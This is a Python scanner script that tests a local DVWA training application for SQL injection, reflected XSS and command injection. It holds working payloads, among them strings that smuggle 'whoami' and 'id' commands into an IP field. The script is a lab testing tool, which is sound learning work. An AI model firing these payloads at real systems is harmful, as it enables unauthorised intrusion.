#!/usr/bin/env python3

import requests
import json
import datetime
import re

TARGET_URL = "http://localhost/DVWA"   # ✅ updated for your setup
DVWA_USER  = "admin"
DVWA_PASS  = "password"

session  = requests.Session()
findings = []

def log(msg, level="INFO"):
    colors = {"INFO": "\033[94m", "WARN": "\033[93m",
              "VULN": "\033[91m", "OK":   "\033[92m", "END": "\033[0m"}
    tag = colors.get(level, "") + f"[{level}]" + colors["END"]
    print(f"{tag} {msg}")

def add_finding(title, severity, description):
    findings.append({"title": title, "severity": severity, "description": description})
    log(f"FOUND: {title} [{severity}]", "VULN")

def dvwa_login():
    log("Trying to login to DVWA...", "INFO")
    try:
        r = session.get(f"{TARGET_URL}/login.php", timeout=10)
        token_match = re.search(r"user_token.*?value='([a-f0-9]+)'", r.text)
        token = token_match.group(1) if token_match else ""
        r = session.post(f"{TARGET_URL}/login.php", data={
            "username": DVWA_USER,
            "password": DVWA_PASS,
            "Login":    "Login",
            "user_token": token
        }, timeout=10)
        if "logout" in r.text.lower():
            log("Login successful!", "OK")
            return True
        else:
            log("Login failed. Is DVWA running?", "WARN")
            return False
    except Exception as e:
        log(f"Cannot connect to DVWA: {e}", "WARN")
        return False

def test_sqli():
    log("Testing SQL Injection...", "INFO")
    url = f"{TARGET_URL}/vulnerabilities/sqli/"
    payloads = ["' OR '1'='1", "1' UNION SELECT null,null--"]
    for payload in payloads:
        try:
            r = session.get(url, params={"id": payload, "Submit": "Submit"}, timeout=10)
            if any(x in r.text for x in ["First name", "admin", "Surname"]):
                add_finding("SQL Injection", "CRITICAL",
                            f"Payload worked: {payload}")
                return
        except Exception as e:
            log(f"SQLi error: {e}", "WARN")

def test_xss():
    log("Testing XSS...", "INFO")
    url = f"{TARGET_URL}/vulnerabilities/xss_r/"
    payloads = ["<script>alert('XSS')</script>", "<img src=x onerror=alert(1)>"]
    for payload in payloads:
        try:
            r = session.get(url, params={"name": payload}, timeout=10)
            if payload in r.text:
                add_finding("Reflected XSS", "HIGH",
                            f"Payload reflected: {payload}")
                return
        except Exception as e:
            log(f"XSS error: {e}", "WARN")

def test_cmd_injection():
    log("Testing Command Injection...", "INFO")
    url = f"{TARGET_URL}/vulnerabilities/exec/"
    payloads = [("127.0.0.1; whoami", "www-data"),
                ("127.0.0.1 | id",    "uid=")]
    for payload, indicator in payloads:
        try:
            r = session.post(url, data={"ip": payload, "Submit": "Submit"}, timeout=10)
            if indicator in r.text:
                add_finding("Command Injection", "CRITICAL",
                            f"Payload worked: {payload}")
                return
        except Exception as e:
            log(f"CMD error: {e}", "WARN")

def save_report():
    report = {
        "target":   TARGET_URL,
        "date":     str(datetime.datetime.now()),
        "total":    len(findings),
        "findings": findings
    }
    with open("report.json", "w") as f:
        json.dump(report, f, indent=2)
    log("Report saved to report.json", "OK")
    print("\n--- RESULTS ---")
    for f in findings:
        print(f"  [{f['severity']}] {f['title']} — {f['description']}")
    print("---------------")

def main():
    print("\n=== DVWA Scanner ===\n")
    if dvwa_login():
        test_sqli()
        test_xss()
        test_cmd_injection()
    save_report()

if __name__ == "__main__":
    main()
